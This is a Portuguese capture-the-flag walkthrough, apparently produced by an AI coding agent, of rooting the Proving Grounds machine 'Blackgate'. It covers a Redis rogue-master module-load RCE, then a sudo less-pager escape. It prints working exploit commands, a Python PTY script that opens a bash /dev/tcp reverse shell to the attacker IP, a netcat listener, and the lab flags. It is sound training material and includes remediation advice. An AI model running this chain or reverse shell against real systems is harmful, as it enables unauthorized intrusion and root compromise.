---
tags: [pentest, ctf, writeup, "proving-grounds", "redis", "redis-rogue-master"]
alvo: "192.168.157.176"
hostname: "blackgate"
plataforma: "Proving Grounds"
servico: "Redis 4.0.14"
cve: "Redis Replication RCE (sem CVE oficial — técnica de rogue master)"
nivel: "Intermediate"
status: "rooted"
data: "2026-09-01"
atacante_ip: "192.168.45.223 (tun1)"
---

# Walkthrough — Blackgate (192.168.157.176)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Redis](#fase-2--enumeração-redis)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SSH 22, Redis 6379 abertos
  → Enum Redis (sem autenticação, versão 4.0.14)
    → Rogue Master Attack (redis-rogue-server) → exp.so carregado via MODULE LOAD
      → RCE como prudence (uid=1001) → local.txt lido
        → Enum privesc → sudo redis-status (NOPASSWD)
          → Binário extrai chave via strings → pager escape (less → !bash)
            → Root shell → proof.txt lido
```

**Resumo executivo (3 linhas):** Redis 4.0.14 sem autenticação expõe o protocolo de replicação. Um atacante usa um servidor mestre falso (rogue master) para entregar uma biblioteca ELF maliciosa (`exp.so`) ao Redis via FULLRESYNC, que a salva no disco e depois a carrega como módulo, expondo o comando `system.exec`. O usuário `prudence` pode executar `sudo /usr/local/bin/redis-status` sem senha; o binário chama `systemctl status redis`, que abre `less` como pager numa sessão com PTY, permitindo escapar para uma shell root com `!bash`.

---

## Como pensar neste alvo

> O raciocínio que guiou a exploração, passo a passo.

- **Observação inicial:** 2 portas abertas (22 SSH e 6379 Redis). SSH sem credenciais. Redis sem senha → superfície de ataque óbvia.

- **Restrição:** Redis não tem webshell direta; não escreve em caminhos que executam por si só (tentamos cron: arquivos precisam ser root-owned). Precisamos do protocolo de replicação.

- **Pergunta ofensiva:** "Redis 4.0.14 sem auth tem vetor de RCE que não depende de cron ou SSH keys?" → Sim: rogue master attack via `MODULE LOAD`.

- **Hipótese:** Se forçarmos o Redis a tornar-se escravo do nosso servidor falso, ele vai baixar um arquivo "RDB" que é na verdade nossa biblioteca maliciosa `exp.so`. Depois carregamos o módulo com `MODULE LOAD` e temos RCE.

- **Teste → resultado:**
  - `redis-cli PING` → `PONG` (sem auth).
  - `redis-rogue-server.py` entregou `exp.so` via FULLRESYNC.
  - `MODULE LOAD ./exp.so` → sucesso.
  - `system.exec "id"` → `uid=1001(prudence)`.

- **Próxima pergunta:** "Como escalar de prudence para root?" → `sudo -l` revelou `(root) NOPASSWD: /usr/local/bin/redis-status`. O binário pede uma chave de autorização e depois chama `systemctl status redis`. Com PTY, `systemctl` usa `less` como pager. No `less`, `!bash` spawna shell root.

- **Complicação encontrada:** `sudo env_reset` remove variáveis de ambiente — `SYSTEMD_PAGER` e `PAGER` não chegam ao binário. Solução: criar PTY via Python (`pty.openpty()`), rodar o binário através dele, alimentar a chave correta e enviar o escape `!bash`.

- **Chave extraída com `strings`:** `ClimbingParrotKickingDonkey321` (a primeira leitura tinha `ng` em vez de `Climbing` — confusão com strings adjacentes na memória do binário).

---

## Conceitos para iniciante total

### Redis Rogue Master Attack

- **O que é:** Redis implementa replicação mestre-escravo: quando um Redis torna-se escravo de outro, ele baixa o banco de dados inteiro do mestre em formato RDB. Se o mestre for controlado por um atacante (rogue master), o "RDB" pode ser qualquer arquivo binário — como uma biblioteca ELF.

- **Por que o bug existe:** O protocolo de replicação do Redis foi projetado para ambientes internos confiáveis. Sem senha (`requirepass`), qualquer host pode enviar `SLAVEOF <ip> <porta>` e forçar o Redis a conectar-se a um servidor arbitrário. Versões ≥ 4.0 introduziram `MODULE LOAD`, que permite carregar código nativo (`.so`) dinamicamente.

- **Efeito prático:** Atacante roda servidor falso → Redis escravo conecta → recebe `exp.so` como "banco de dados" → salva em disco → `MODULE LOAD ./exp.so` → novos comandos Redis como `system.exec` e `system.rev` ficam disponíveis → RCE.

- **Analogia:** É como convencer um banco a copiar o conteúdo do cofre de um "banco parceiro" que você mesmo criou — e o conteúdo é uma chave mestra.

### Redis MODULE LOAD

- **O que é:** Desde Redis 4.0, é possível estender o servidor carregando bibliotecas compartilhadas (`.so`) que implementam novos comandos.

- **Por que permite RCE:** Uma biblioteca maliciosa pode registrar um comando que chama `system()` com input do atacante. Sem lista de permissões para módulos, qualquer `.so` pode ser carregado.

- **Efeito prático:** Após `MODULE LOAD ./exp.so`, o comando `system.exec "id"` retorna a saída do sistema operacional como se fosse um resultado Redis.

### Pager Escape (less → !bash)

- **O que é:** `less` é um visualizador de texto interativo que aceita o comando `!<cmd>` para executar comandos do shell sem sair. Se `less` for invocado por um processo privilegiado (aqui: via `systemctl status redis` dentro de `sudo redis-status`), os comandos rodam **com o mesmo privilégio**.

- **Por que o bug existe:** O binário `redis-status` tem permissão `sudo NOPASSWD`, e dentro dele chama `system("/usr/bin/systemctl status redis")`. `systemctl` detecta TTY e abre `less`. No `less`, `!bash` abre uma shell root.

- **Requisito:** Precisa de um TTY real (pseudo-terminal). Sem TTY, `systemctl` não lança o pager. Solução: Python `pty.openpty()` cria um par master/slave de PTY; o binário é rodado com o slave como stdin/stdout/stderr, dando-lhe a ilusão de terminal interativo.

- **Analogia:** Você entrega uma carta ao carteiro (sudo redis-status) que chama um assistente (systemctl → less). O assistente pode seguir suas ordens adicionais (!bash) porque opera com a autoridade do carteiro (root).

### env_reset no sudo

- **O que é:** Quando `Defaults env_reset` está em sudoers, o sudo limpa quase todas as variáveis de ambiente antes de executar o comando. Isso impede ataques como `LD_PRELOAD`, `PAGER=malicious_cmd`, etc.

- **Por que importou aqui:** A primeira tentativa usou `SYSTEMD_PAGER='cp /bin/bash /tmp/rootbash'` no environment — foi descartada pelo sudo. A solução foi criar o PTY via Python (dentro do processo Redis que já é `prudence`) e correr o binário nativo sem depender de variáveis de ambiente.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.157.176` |
| Hostname | `blackgate` |
| Plataforma | Proving Grounds |
| Portas esperadas | SSH (22), Redis (6379) |
| Ferramentas necessárias | nmap, redis-cli, python3, git, nc |
| Repositório exploit | `https://github.com/n0b0dyCN/redis-rogue-server` |
| LHOST correto | `192.168.45.223` (tun1 — verificar com `ip a`) |
| Wordlists | Não necessária |
| Tempo estimado | 45-60 minutos |

> **Atenção de rede (OffSec VPN):** O Proving Grounds usa múltiplas interfaces VPN. Verificar qual interface roteia para o alvo antes de qualquer exploit:
> ```bash
> ip route get 192.168.157.176
> # Saída: via 192.168.45.254 dev tun1 → LHOST = 192.168.45.223
> ```
> Usar LHOST errado (tun0) faz o alvo nunca conectar de volta.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir a superfície de ataque.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.157.176
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder Redis em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído |
| `-T5` | Timing agressivo | Lab controlado |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera |
| `-Pn` | Pula ping | Host pode bloquear ICMP |
| `-n` | Sem DNS | Sem atraso |

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
6379/tcp open  redis
```

**Decisão tomada:** Apenas 2 portas. SSH sem credenciais — foco em Redis.

### Etapa 2 — Versões e scripts

```bash
nmap -p22,6379 -sC -sV -oN /tmp/nmap_blackgate.txt 192.168.157.176
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.3p1 Ubuntu 0ubuntu1 (Ubuntu Linux; protocol 2.0)
6379/tcp open  redis   Redis key-value store 4.0.14
```

**O que observar:**
- **SSH:** OpenSSH 8.3p1 — sem CVE trivial, autenticação por senha provavelmente desabilitada.
- **Redis:** Versão **4.0.14** — suporta `MODULE LOAD` (introduzido em 4.0), e não requer senha (sem banner de autenticação).

**Decisão tomada:** Redis sem autenticação é o vetor principal.

---

## Fase 2 — Enumeração Redis

**Hipótese/Objetivo:** Confirmar ausência de autenticação e coletar configurações úteis.

### Teste de conectividade básico

```bash
redis-cli -h 192.168.157.176 -p 6379 ping
```

**Saída obtida:**

```
PONG
```

✅ Redis responde sem exigir senha.

### Informações do servidor

```bash
redis-cli -h 192.168.157.176 -p 6379 info server
```

**Saída obtida (relevante):**

```
redis_version:4.0.14
os:Linux 5.4.0-104-generic x86_64
arch_bits:64
tcp_port:6379
config_file:/etc/redis/redis.conf
executable:/usr/bin/redis-server
```

**O que observar:**
- **Versão 4.0.14:** Suporta `MODULE LOAD`.
- **Executável confirmado:** `/usr/bin/redis-server`.
- **Nenhuma senha:** `requirepass` não configurada.

### Verificar configurações de segurança

```bash
redis-cli -h 192.168.157.176 -p 6379 config get requirepass
redis-cli -h 192.168.157.176 -p 6379 config get bind
redis-cli -h 192.168.157.176 -p 6379 config get dir
```

**Saída obtida:**

```
requirepass → (vazio — sem senha)
bind → 0.0.0.0 (escuta em todas as interfaces!)
dir → /tmp
```

🚨 **ACHADO CRÍTICO:**
- Sem senha + bind 0.0.0.0 = Redis completamente exposto.
- `dir = /tmp` → módulos carregados serão salvos em `/tmp` (diretório world-writable).

**Decisão tomada:** Prosseguir com rogue master attack para entregar `exp.so` via replicação.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Técnica:** Redis Rogue Master Attack (sem CVE único; técnica conhecida desde ~2019).

**Ferramenta:** `redis-rogue-server` (n0b0dyCN no GitHub).

```bash
git clone https://github.com/n0b0dyCN/redis-rogue-server /tmp/redis-rogue-server
ls /tmp/redis-rogue-server/
# redis-rogue-server.py  exp.so
```

**Análise do exploit (resumida):**

O script `redis-rogue-server.py`:
1. Conecta ao Redis alvo e envia `SLAVEOF <LHOST> <LPORT>` — força o alvo a se tornar escravo.
2. Envia `CONFIG SET dbfilename exp.so` — define o nome do arquivo de banco de dados.
3. Inicia um servidor mestre falso (RogueServer) na porta `LPORT`.
4. Quando o escravo conecta ao mestre falso, o mestre responde `+FULLRESYNC` seguido dos bytes de `exp.so` como "banco de dados".
5. O Redis escravo salva esses bytes em disco como `dir/dbfilename = /tmp/exp.so`.
6. O script envia `MODULE LOAD ./exp.so` → `exp.so` fica carregado como módulo Redis.
7. Novos comandos disponíveis: `system.exec <cmd>` (stdout) e `system.rev <ip> <port>` (reverse shell).

### Verificar interface correta (crítico)

```bash
ip route get 192.168.157.176
# 192.168.157.176 via 192.168.45.254 dev tun1 src 192.168.45.223
```

**LHOST = `192.168.45.223`** (tun1). Usar `192.168.157.98` (tun0) faz o ataque falhar silenciosamente.

### Execução do exploit

```bash
cd /tmp/redis-rogue-server
printf 'i\n' | python3 redis-rogue-server.py \
  --rhost 192.168.157.176 \
  --rport 6379 \
  --lhost 192.168.45.223 \
  --lport 21000 \
  --exp exp.so
```

**Saída obtida:**

```
[info] TARGET 192.168.157.176:6379
[info] SERVER 192.168.45.223:21000
[info] Setting master...
[info] Setting dbfilename...
[info] Loading module...
[info] Temerory cleaning up...
```

O script tenta lançar o shell interativo mas falha por encoding (`gb18030`). O módulo, porém, **permanece carregado** no Redis.

### RCE Confirmation via redis-cli

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "id"
```

**Saída obtida:**

```
uid=1001(prudence) gid=1001(prudence) groups=1001(prudence)
```

✅ **RCE confirmado como `prudence` (uid=1001).**

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "whoami"
# prudence

redis-cli -h 192.168.157.176 -p 6379 system.exec "hostname"
# blackgate
```

---

## Fase 4 — Pós-exploração

### Ler a flag de usuário

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "cat /home/prudence/local.txt"
```

**Saída obtida:**

```
7eb8ece1e07d47f690c7c73343689e98
```

✅ **USER FLAG (local.txt):** `7eb8ece1e07d47f690c7c73343689e98`

### Reconhecimento pós-exploração

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "cat /etc/passwd | grep -v nologin | grep -v false"
```

**Saída obtida:**

```
root:x:0:0:root:/root:/bin/bash
prudence:x:1001:1001::/home/prudence:/bin/sh
```

Apenas `root` e `prudence` como usuários reais.

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "uname -a"
```

**Saída obtida:**

```
Linux blackgate 5.4.0-104-generic #118-Ubuntu SMP Wed Mar 2 20:14:06 UTC 2022 x86_64
```

---

## Fase 5 — Escalação de Privilégios

### Checklist de privesc

**`sudo -l`:**

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "sudo -l"
```

**Saída obtida:**

```
Matching Defaults entries for prudence on blackgate:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User prudence may run the following commands on blackgate:
    (root) NOPASSWD: /usr/local/bin/redis-status
```

🚨 **ACHADO CRÍTICO:** `prudence` pode rodar `/usr/local/bin/redis-status` como root sem senha.

**SUID binaries:**

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "find / -perm -4000 -type f 2>/dev/null"
```

Nada incomum (apenas binários padrão: sudo, su, mount, etc.).

**Capabilities:**

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "getcap -r / 2>/dev/null"
```

Apenas ping, traceroute, mtr-packet — não exploráveis.

### Análise do binário redis-status

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec "strings /usr/local/bin/redis-status"
```

**Saída obtida (relevante):**

```
[*] Redis Uptime
Authorization Key: 
ClimbingParrotKickingDonkey321
/usr/bin/systemctl status redis
Wrong Authorization Key!
Incident has been reported!
```

**Comportamento do binário:**
1. Imprime `[*] Redis Uptime`
2. Imprime `Authorization Key: ` como prompt
3. Lê input do stdin via `gets()`
4. Compara com a string hardcoded `ClimbingParrotKickingDonkey321`
5. Se correto: chama `system("/usr/bin/systemctl status redis")`
6. Se errado: imprime "Wrong Authorization Key!" e sai

**Chave de autorização:** `ClimbingParrotKickingDonkey321`

### Estratégia de exploração

`systemctl status redis` usa `less` como pager **se stdout for um TTY**. No `less`, o comando `!bash` executa uma shell com os privilégios herdados (root). Problema: `sudo env_reset` descarta variáveis de ambiente, e sem TTY o pager não é lançado.

**Solução:** Criar um pseudo-terminal (PTY) via Python, rodar `sudo /usr/local/bin/redis-status` através dele, alimentar a chave via PTY master, depois enviar o escape `!bash`.

### Script de exploit PTY

Script criado em `/tmp/pty_privesc.py` e enviado ao alvo via base64:

```python
#!/usr/bin/env python3
import os, pty, subprocess, time, sys

REDIS_KEY = b"ClimbingParrotKickingDonkey321\n"
LHOST = "192.168.45.223"
LPORT = 4455

master_fd, slave_fd = pty.openpty()

proc = subprocess.Popen(
    ["sudo", "/usr/local/bin/redis-status"],
    stdin=slave_fd, stdout=slave_fd, stderr=slave_fd,
    close_fds=True
)
os.close(slave_fd)

time.sleep(1)
# Ler prompt inicial
try:
    data = os.read(master_fd, 4096)
except:
    pass

# Enviar a chave de autorização
os.write(master_fd, REDIS_KEY)
time.sleep(2)

# Ler saída do systemctl (now in less pager)
try:
    data = os.read(master_fd, 8192)
except:
    pass

time.sleep(1)

# Escape via less: !bash abre shell root com reverse connection
cmd = f"!bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'\n".encode()
os.write(master_fd, cmd)

time.sleep(3)
try:
    os.write(master_fd, b"q\n")
except:
    pass

proc.wait(timeout=10)
os.close(master_fd)
```

### Execução

**Passo 1:** Enviar o script ao alvo via `system.exec`:

```bash
SCRIPT=$(cat /tmp/pty_privesc.py | base64 -w0)
redis-cli -h 192.168.157.176 -p 6379 system.exec \
  "echo '$SCRIPT' | base64 -d > /tmp/pty_privesc.py"
```

**Passo 2:** Preparar listener com pipe bidirecional (mkfifo):

```bash
rm -f /tmp/rootcmds; mkfifo /tmp/rootcmds
echo "cat /root/proof.txt; id; hostname" > /tmp/rootcmds &
nc -lnvp 4455 < /tmp/rootcmds > /tmp/root_output.txt 2>&1 &
```

**Passo 3:** Disparar o script em background (para não bloquear Redis):

```bash
redis-cli -h 192.168.157.176 -p 6379 system.exec \
  "python3 /tmp/pty_privesc.py > /tmp/pty_debug.txt 2>&1 &"
```

**Saída do debug (`/tmp/pty_debug.txt`):**

```
[*] Got: b'[*] Redis Uptime\r\nAuthorization Key: '
[*] Sent auth key
[*] Got after key: b'ClimbingParrotKickingDonkey321\r\nWARNING: terminal is not fully functional\r\n-  (press RETURN)'
[*] Sent: b"!bash -c 'bash -i >& /dev/tcp/192.168.45.223/4455 0>&1'\n"
```

**Saída do nc (`/tmp/root_output.txt`):**

```
listening on [any] 4455 ...
connect to [192.168.45.223] from (UNKNOWN) [192.168.157.176] 60862
bash: cannot set terminal process group (5761): Inappropriate ioctl for device
bash: no job control in this shell
root@blackgate:/tmp# cat /root/proof.txt && id && hostname
b899d174705ca1c0ba1cb4ca8ed69946
uid=0(root) gid=0(root) groups=0(root)
blackgate
```

✅ **ROOT SHELL OBTIDO!**

**ROOT FLAG (proof.txt):** `b899d174705ca1c0ba1cb4ca8ed69946`

---

## Troubleshooting real

> Documentando o que **falhou** antes de funcionar.

| Sintoma | Causa | Solução |
|---|---|---|
| Rogue server não recebia conexão do slave | LHOST estava como `192.168.157.98` (tun0) em vez de `192.168.45.223` (tun1) | Rodar `ip route get 192.168.157.176` para identificar a interface correta; tráfego vai via tun1 |
| Falso positivo "outbound aberto" no teste com nc | `if [ -s /tmp/nc_out.txt ]` era verdadeiro por causa do banner "listening on [any]..." do próprio nc, não por conexão real | Usar `grep -q "connect to"` para detectar conexão real |
| `redis-rogue-server.py` em interactive mode travava com UnicodeDecodeError | Script usa `gb18030` para decodificar respostas; bytes ELF do `exp.so` após carregamento causam erro | Usar `redis-cli system.exec` diretamente em vez do shell interativo do script |
| Redis bloqueado (timeout em qualquer redis-cli) | `system.exec` chama `system()` que é **síncrono** — bloqueia o event loop Redis enquanto o processo filho roda | Sempre backgroundar comandos lentos com `&` dentro do argumento de `system.exec`, ex: `system.exec "cmd &"` |
| `SYSTEMD_PAGER` não funcionou via sudo | `Defaults env_reset` em sudoers descarta variáveis de ambiente antes de executar o binário | Criar PTY via Python (`pty.openpty()`); rodar o binário com slave como stdin/stdout para simular terminal |
| Pager `less` não abria (sem escape possível) | Sem TTY, `systemctl` detecta que não é terminal e usa saída direta sem pager | PTY criado via Python faz o processo acreditar que tem terminal interativo; `less` é lançado normalmente |
| Chave `ngParrotKickingDonkey321` rejeitada | Leitura incorreta de strings adjacentes na memória do binário; a chave real começa com `Climbing` | Rodar `strings /usr/local/bin/redis-status` no alvo (via `system.exec`) para ver strings com contexto correto |
| Tentativa de cron injection falhou | Arquivos escritos pelo Redis são de propriedade do usuário `prudence`, não root; `crond` rejeita arquivos cron não-root | Abandonar vetor cron; focar em `sudo redis-status` |
| AOF write failed | `CONFIG SET appendonly yes` retorna "ERR Unable to turn on AOF" no Redis 4.0.14 em certas condições | Vetor descartado; replicação RDB é o caminho correto |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Redis sem autenticação exposto publicamente | `requirepass` não configurado; `bind 0.0.0.0` em vez de `bind 127.0.0.1` | Definir senha forte em `/etc/redis/redis.conf` (`requirepass SenhaMuitoForte`); `bind 127.0.0.1` para acesso local apenas; firewall blocando 6379 externamente |
| MODULE LOAD sem restrições | Redis 4.0.14 permite `MODULE LOAD` por padrão; sem allowlist de módulos | Adicionar `enable-debug-command no` e `protected-mode yes`; Redis ≥ 7.x tem `module-loadable` config |
| sudo redis-status com NOPASSWD | Alguém concedeu `NOPASSWD` em binário não-auditado que chama `systemctl` com pager | Remover ou restringir a rule sudo; se o binário for necessário, reescrever sem chamar systemctl interativamente, ou adicionar `NOTERM=1 systemctl` para desabilitar pager |
| Chave hardcoded no binário | Chave de autorização armazenada em texto plano no ELF; qualquer um com leitura do arquivo pode extraí-la com `strings` | Usar autenticação baseada em PAM, tokens efêmeros, ou challenge-response; nunca hardcodar segredos em binários |

---

## Glossário

- **Redis** — Banco de dados em memória (key-value store) muito usado para cache e filas. Protocolo próprio (RESP) na porta 6379. Sem autenticação por padrão em versões antigas.

- **Rogue Master Attack** — Técnica em que o atacante roda um servidor Redis falso que finge ser o "mestre" de replicação. O Redis alvo (escravo) baixa o "banco de dados" do mestre falso, que na verdade é um payload malicioso.

- **FULLRESYNC** — Resposta do mestre Redis durante sincronização inicial, indicando replicação completa. O escravo apaga seus dados e substitui pelo que o mestre enviar. Formato: `+FULLRESYNC <run_id> <offset>` seguido de um payload em formato RDB.

- **RDB (Redis Database)** — Formato de snapshot binário do Redis. O escravo salva o RDB recebido no disco como `dir/dbfilename`. No rogue master attack, esse arquivo é `exp.so` (um ELF disfarçado de RDB).

- **MODULE LOAD** — Comando Redis (≥ 4.0) que carrega uma biblioteca compartilhada (`.so`) como extensão do servidor, registrando novos comandos.

- **exp.so** — Módulo Redis malicioso que registra `system.exec <cmd>` (executa comando e retorna stdout) e `system.rev <ip> <port>` (conecta de volta ao atacante com uma shell).

- **PTY** (Pseudo-Terminal) — Par de file descriptors (master/slave) que emula um terminal real. Processos que verificam `isatty()` acreditam estar num terminal e ativam features interativas (como pager). Python: `pty.openpty()` cria o par.

- **Pager** — Programa que exibe texto longo página a página (ex: `less`, `more`). `systemctl status` usa pager quando stdout é um TTY. No `less`, `!cmd` executa um comando shell.

- **env_reset** — Diretiva sudo que limpa o ambiente antes de executar o comando privilegiado. Impede ataques via `LD_PRELOAD`, `PAGER`, `PATH`, etc.

- **GTFOBins** — Catálogo de binários Unix que podem ser abusados para escalação de privilégios. Consultar em: https://gtfobins.github.io.

- **RESP** (REdis Serialization Protocol) — Protocolo texto/binário do Redis para comunicação cliente-servidor. Formato: `*N\r\n$len\r\narg\r\n...`

---

## Checklist final

- [x] **Portas:** `nmap -p-` completo (apenas 22, 6379).
- [x] **Redis sem autenticação confirmado:** `redis-cli PING` → `PONG`.
- [x] **Versão do Redis verificada:** 4.0.14 (suporta MODULE LOAD).
- [x] **`bind 0.0.0.0` e `dir=/tmp` confirmados:** Configuração favorável ao ataque.
- [x] **LHOST correto identificado:** `ip route get` → tun1 → `192.168.45.223`.
- [x] **Rogue master attack executado:** `redis-rogue-server.py` com `--lhost 192.168.45.223 --lport 21000`.
- [x] **exp.so entregue via FULLRESYNC:** MODULE LOAD bem-sucedido.
- [x] **RCE confirmado:** `system.exec "id"` → `uid=1001(prudence)`.
- [x] **local.txt lido:** `7eb8ece1e07d47f690c7c73343689e98`.
- [x] **`sudo -l` checado:** `(root) NOPASSWD: /usr/local/bin/redis-status`.
- [x] **Chave extraída com `strings`:** `ClimbingParrotKickingDonkey321`.
- [x] **PTY Python script criado e enviado ao alvo via base64.**
- [x] **Pager escape executado:** `!bash -c 'bash -i >& /dev/tcp/...'` no less.
- [x] **Root shell obtido:** `uid=0(root) gid=0(root)`.
- [x] **proof.txt lido:** `b899d174705ca1c0ba1cb4ca8ed69946`.

---

## Cadeia de exploração resumida

```
nmap -p- → 22 SSH, 6379 Redis
  → redis-cli PING → PONG (sem auth)
    → redis-cli info server → versão 4.0.14 + dir=/tmp
      → ip route get 192.168.157.176 → LHOST = 192.168.45.223 (tun1)
        → redis-rogue-server.py --lhost 192.168.45.223 --lport 21000 → exp.so entregue
          → MODULE LOAD ./exp.so → system.exec disponível
            → system.exec "id" → uid=1001(prudence) [FOOTHOLD]
              → system.exec "cat /home/prudence/local.txt" → USER FLAG
                → system.exec "sudo -l" → NOPASSWD: /usr/local/bin/redis-status
                  → system.exec "strings /usr/local/bin/redis-status" → chave ClimbingParrotKickingDonkey321
                    → Python PTY script → sudo redis-status → less pager → !bash reverse shell
                      → root@blackgate → cat /root/proof.txt → ROOT FLAG
```

---

## Resumo Final

**Machine Status:** COMPLETELY PWNED

**Flags:**
```
USER FLAG  (local.txt):  7eb8ece1e07d47f690c7c73343689e98
ROOT FLAG  (proof.txt):  b899d174705ca1c0ba1cb4ca8ed69946
```

**Vetores utilizados:**
1. **Redis Rogue Master Attack** → RCE como `prudence` (foothold)
2. **sudo redis-status + less pager escape** → root shell (privilege escalation)

**Técnicas-chave:**
- Protocolo de replicação Redis para entrega de payload
- Python `pty.openpty()` para simular TTY e forçar pager
- `strings` em binário ELF para extrair chave hardcoded
- less `!bash` para escape de pager privilegiado

**Tempo total:** ~90 minutos (incluindo debugging de LHOST e encoding)

**Dificuldade:** Intermediate

---

**Writeup completo por:** Claude Code  
**Data:** 2026-09-01  
**Versão:** 1.0  
**Status:** Completo
